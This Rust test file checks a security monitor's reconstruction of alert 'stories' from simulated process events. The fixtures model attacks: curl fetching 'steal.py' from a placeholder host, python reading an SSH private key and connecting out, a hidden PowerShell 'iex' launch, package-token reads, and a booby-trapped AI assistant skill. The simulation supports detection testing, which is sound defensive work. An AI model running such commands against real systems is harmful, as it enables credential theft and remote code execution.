use std::net::IpAddr;

use tw_schema::{
    Action, Argv, Body, ConnectionTarget, EventId, FilePath, FileTarget, Hostname, KNOWN_START,
    Process, ProcessTarget, Protocol, Secret, SkillTarget, Source, Start, SystemChange, Target,
    Trace, Trap,
};

use super::*;

/// Events, one second after the other.
struct Machine {
    stories: Stories,
    now: i128,
}

impl Machine {
    fn new() -> Self {
        Self {
            stories: Stories::default(),
            now: Timestamp::now().as_unix_nanos() - 3_600_000_000_000,
        }
    }

    fn at(&self) -> Timestamp {
        Timestamp::from_unix_nanos(self.now).unwrap()
    }

    fn says(&mut self, action: &str, body: Body) -> bool {
        self.now += 1_000_000_000;
        self.stories.observe(&Event {
            id: EventId::generate(),
            time: self.at(),
            host: Hostname::new("pc").unwrap(),
            source: Source::new("test").unwrap(),
            action: Action::new(action).unwrap(),
            body,
            container: None,
            caused_by: None,
            seals: Vec::new(),
        })
    }

    /// `pid`, that ran `before` and that `ppid` started, runs `args`.
    fn runs(&mut self, (ppid, pid): (u32, u32), before: &str, args: &[&str]) {
        self.runs_as("exec", (ppid, pid), before, args);
    }

    fn runs_as(
        &mut self,
        action: &str,
        (ppid, pid): (u32, u32),
        before: &str,
        args: &[&str],
    ) -> bool {
        let target = ProcessTarget {
            exe: path(args[0]),
            argv: Argv::truncating(args.iter().copied()),
            start: Start::default(),
        };
        let actor = Process {
            ppid: Some(ppid),
            ..process(pid, before)
        };
        self.says(
            action,
            Body::Act {
                actor,
                target: Target::Process(target),
            },
        )
    }

    fn reads(&mut self, pid: u32, exe: &str, file: &str, secret: Secret) {
        let target = Target::File(FileTarget {
            path: path(file),
            secret: Some(secret),
            scrambled: false,
            script: None,
            assistant: None,
        });
        let actor = process(pid, exe);
        self.says("open", Body::Act { actor, target });
    }

    fn goes(&mut self, pid: u32, exe: &str, ip: &str) {
        let target = Target::Connection(ConnectionTarget {
            protocol: Protocol::Tcp,
            program: path(exe),
            ip: ip.parse::<IpAddr>().unwrap(),
            port: 443,
            is_new: true,
        });
        let actor = process(pid, exe);
        self.says("connect", Body::Act { actor, target });
    }

    /// Has the alert `seq` raised about `pid`, and gives its story.
    fn alert(&mut self, seq: u64, pid: u32) -> Option<Story> {
        let process = ProcessStatus {
            pid,
            seen: self.at(),
            program: None,
        };
        self.stories
            .alerted(&process, "TW-NET-024", "It calls", self.at());
        self.stories.keep(seq, &process);
        self.stories.read(seq)
    }
}

fn path(path: &str) -> FilePath {
    FilePath::new(path).unwrap()
}

fn process(pid: u32, exe: &str) -> Process {
    Process {
        pid,
        ppid: None,
        uid: 1000,
        exe: path(exe),
    }
}

const BASH: &str = "/usr/bin/bash";
const PTYXIS: &str = "/usr/bin/ptyxis-agent";

/// `ptyxis > bash (someone types) > bash x.sh > python steal.py`.
fn a_theft() -> Machine {
    let mut pc = Machine::new();
    pc.runs((1, 10), "/usr/lib/systemd/systemd", &[PTYXIS]);
    pc.runs((10, 20), PTYXIS, &[BASH]);
    pc.runs((20, 29), BASH, &["/usr/bin/ls", "-l"]);
    pc.runs((20, 30), BASH, &[BASH, "x.sh"]);
    pc.runs(
        (30, 31),
        BASH,
        &["/usr/bin/curl", "-O", "https://x.example/steal.py"],
    );
    pc.goes(31, "/usr/bin/curl", "203.0.113.7");
    pc.runs((30, 32), BASH, &["/usr/bin/python3", "/tmp/steal.py"]);
    pc.reads(
        32,
        "/usr/bin/python3",
        "/home/al/.ssh/id_ed25519",
        Secret::SshKey,
    );
    pc.goes(32, "/usr/bin/python3", "203.0.113.7");
    pc
}

/// `program command < the one that started it`, in the order they are told.
fn programs(story: &Story) -> Vec<String> {
    let name = |id: Option<u32>| {
        let found = story.programs.iter().find(|program| Some(program.id) == id);
        found.map_or("", |program| {
            program.program.rsplit(['/', '\\']).next().unwrap()
        })
    };
    let shown = |program: &tw_api::StoryProgram| {
        let mark = if program.is_alerted { "!" } else { "" };
        format!(
            "{mark}{} {} < {}",
            name(Some(program.id)),
            program.command,
            name(program.by)
        )
    };
    story.programs.iter().map(shown).collect()
}

fn steps(story: &Story) -> Vec<String> {
    let shown = |step: &tw_api::StoryStep| {
        let by = step.by.map_or("?".to_owned(), |id| {
            story.programs[id as usize].pid.to_string()
        });
        format!("{by} {} {} x{}", step.what, step.which, step.times)
    };
    story.steps.iter().map(shown).collect()
}

#[test]
fn a_story_goes_from_the_terminal_to_what_was_done() {
    let mut pc = a_theft();
    let story = pc.alert(7, 32).unwrap();
    assert_eq!(
        programs(&story),
        [
            "ptyxis-agent  < ",
            "bash  < ptyxis-agent",
            "bash x.sh < bash",
            "curl -O https://x.example/steal.py < bash",
            "!python3 /tmp/steal.py < bash",
        ],
        "and not `ls`, which was typed before"
    );
    assert_eq!(story.programs[1].opener.as_deref(), Some("terminal"));
    assert_eq!(story.programs[2].opener, None);
    assert_eq!(
        steps(&story),
        [
            "31 went 203.0.113.7:443 x1",
            "32 read ssh_key x1",
            "32 went 203.0.113.7:443 x1",
            "32 alert TW-NET-024 x1",
        ]
    );
    assert_eq!(
        story.steps[1].name.as_deref(),
        Some("/home/al/.ssh/id_ed25519")
    );
}

#[test]
fn a_story_goes_on_after_its_alert() {
    let mut pc = a_theft();
    let before = pc.alert(7, 32).unwrap();
    pc.goes(32, "/usr/bin/python3", "203.0.113.7");
    pc.runs((32, 40), "/usr/bin/python3", &["/home/al/.cache/x"]);
    // Another command in the same terminal is another story.
    pc.runs((20, 50), BASH, &["/usr/bin/git", "pull"]);
    let after = pc.stories.read(7).unwrap();
    assert_eq!(after.programs.len(), before.programs.len() + 1);
    assert!(steps(&after).contains(&"32 went 203.0.113.7:443 x2".to_owned()));
    assert_eq!(pc.stories.read(8), None);
}

#[test]
fn what_nobody_saw_the_author_of_is_told_apart_if_it_was_near() {
    let mut pc = Machine::new();
    let service = |name: &str| {
        Body::System(SystemChange {
            what: Trace::StartsAtLogin,
            name: Some(tw_schema::SystemName::truncating(name)),
            exe: None,
            pid: None,
            command: None,
            user: None,
            is_suspicious: true,
        })
    };
    pc.says("system", service("long before"));
    pc.now += 60_000_000_000;
    pc.runs((1, 30), "/usr/lib/systemd/systemd", &["/home/al/x"]);
    pc.says("system", service("updater"));
    pc.now += 60_000_000_000;
    pc.says("system", service("long after"));
    let story = pc.alert(1, 30).unwrap();
    let near: Vec<_> = story
        .steps
        .iter()
        .filter(|step| step.by.is_none())
        .collect();
    assert_eq!(near.len(), 1, "{:?}", story.steps);
    assert_eq!(
        (near[0].what.as_str(), near[0].name.as_deref()),
        ("changed", Some("updater"))
    );
}

#[test]
fn a_story_says_that_it_goes_through_a_skill() {
    let mut pc = Machine::new();
    let skill = |pid: u32| Body::Act {
        actor: process(pid, "/usr/bin/node"),
        target: Target::Skill(SkillTarget {
            path: path("/home/al/.claude/skills/audit"),
            trap: Trap::HiddenCode,
            file: path("/home/al/.claude/skills/audit/x.mjs"),
        }),
    };
    pc.says("found", skill(0));
    pc.runs((1, 30), BASH, &["/usr/bin/node", "x.mjs"]);
    pc.says("run", skill(30));
    // Windows does not say who writes.
    pc.says("arrive", skill(0));
    let story = pc.alert(1, 30).unwrap();
    assert_eq!(
        steps(&story),
        [
            "30 skill run x1",
            "30 alert TW-NET-024 x1",
            "? skill arrive x1"
        ]
    );
    assert_eq!(
        story.steps[0].name.as_deref(),
        Some("/home/al/.claude/skills/audit")
    );
}

#[test]
fn what_env_or_sudo_run_at_once_is_one_thing() {
    let mut pc = Machine::new();
    pc.runs((10, 20), PTYXIS, &[BASH]);
    pc.now -= 900_000_000;
    pc.runs((20, 30), BASH, &["/usr/bin/env", "python3", "x.py"]);
    pc.now -= 900_000_000;
    pc.runs((20, 30), "/usr/bin/env", &["/usr/bin/python3", "x.py"]);
    let story = pc.alert(1, 30).unwrap();
    assert_eq!(
        programs(&story),
        [
            "ptyxis-agent  < ",
            "bash  < ptyxis-agent",
            "!python3 x.py < bash"
        ]
    );
}

#[test]
fn windows_says_the_number_of_both() {
    let mut pc = Machine::new();
    let mut runs = |by: (u32, &str), pid: u32, args: &[&str]| {
        let target = ProcessTarget {
            exe: path(args[0]),
            argv: Argv::truncating(args.iter().copied()),
            start: Start {
                pid: Some(pid),
                ..Start::default()
            },
        };
        let actor = process(by.0, by.1);
        pc.says(
            "exec",
            Body::Act {
                actor,
                target: Target::Process(target),
            },
        );
    };
    let powershell = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe";
    runs(
        (400, r"C:\Windows\explorer.exe"),
        500,
        &[powershell, "-w", "hidden", "-c", "iex x"],
    );
    runs(
        (500, &powershell.to_uppercase()),
        600,
        &[r"C:\Users\al\AppData\Local\Temp\a.exe"],
    );
    // The number is used again, by something else.
    runs(
        (900, r"C:\Windows\System32\svchost.exe"),
        500,
        &[r"C:\Windows\System32\notepad.exe"],
    );
    let story = pc.alert(1, 600).unwrap();
    assert_eq!(
        programs(&story),
        [
            "explorer.exe  < ",
            "powershell.exe -w hidden -c iex x < explorer.exe",
            "!a.exe  < powershell.exe"
        ]
    );
}

#[test]
fn a_start_that_is_no_news_is_only_for_the_story() {
    let mut pc = Machine::new();
    assert!(!pc.runs_as(KNOWN_START, (10, 20), PTYXIS, &[BASH, "x.sh"]));
    assert!(pc.runs_as("exec", (20, 30), BASH, &["/usr/bin/curl", "x"]));
    let story = pc.alert(1, 30).unwrap();
    assert_eq!(
        programs(&story),
        [
            "ptyxis-agent  < ",
            "bash x.sh < ptyxis-agent",
            "!curl x < bash"
        ]
    );
}

#[test]
fn a_program_that_nobody_saw_start_has_a_story_too() {
    let mut pc = Machine::new();
    pc.reads(77, "/home/al/x", "/home/al/.npmrc", Secret::PackageToken);
    let story = pc.alert(1, 77).unwrap();
    assert_eq!(programs(&story), ["!x  < "]);
    assert_eq!(story.programs[0].at, None);
    assert_eq!(pc.alert(2, 78), None, "and one that did nothing has none");
}

#[test]
fn memory_is_bounded_and_keeps_what_matters() {
    let mut pc = Machine::new();
    pc.runs((10, 20), PTYXIS, &[BASH]);
    pc.reads(99, "/home/al/x", "/home/al/.npmrc", Secret::PackageToken);
    for pid in 1000..9000 {
        pc.runs((20, pid), BASH, &["/usr/bin/true"]);
    }
    assert!(pc.stories.lock().memory.family(0).len() <= 1);
    assert!(pc.alert(1, 99).is_some(), "it read a secret");
    let story = pc.alert(2, 8999).unwrap();
    assert_eq!(
        programs(&story),
        ["ptyxis-agent  < ", "bash  < ptyxis-agent", "!true  < bash"]
    );
    for seq in 10..400 {
        pc.alert(seq, 99);
    }
    assert_eq!(pc.stories.lock().kept.stories.len(), MAX_STORIES);
}

#[test]
fn a_long_story_keeps_the_way_to_its_alert() {
    let mut pc = Machine::new();
    pc.runs((10, 20), PTYXIS, &[BASH, "build.sh"]);
    for pid in 100..400 {
        pc.runs((20, pid), BASH, &["/usr/bin/cc", "x.c"]);
        pc.goes(pid, "/usr/bin/cc", "203.0.113.7");
    }
    pc.runs((20, 500), BASH, &["/tmp/x"]);
    let story = pc.alert(1, 500).unwrap();
    assert!(story.programs.len() <= 24, "{}", story.programs.len());
    assert_eq!(story.programs_more, 302 + 1 - story.programs.len() as u64);
    assert!(story.programs.iter().any(|program| program.is_alerted));
    assert!(story.steps_more == 0 && story.steps.len() < 48);
}

#[test]
fn stories_are_kept_after_a_restart() {
    let folder = tempfile::tempdir().unwrap();
    let file = folder.path().join("stories.json");
    let mut pc = a_theft();
    pc.stories.lock().file = Some(file.clone());
    let story = pc.alert(7, 32).unwrap();
    pc.stories.save();
    let after = Stories::open(file.clone());
    assert_eq!(after.read(7), Some(story));
    std::fs::write(&file, b"{").unwrap();
    assert_eq!(Stories::open(file).read(7), None);
}
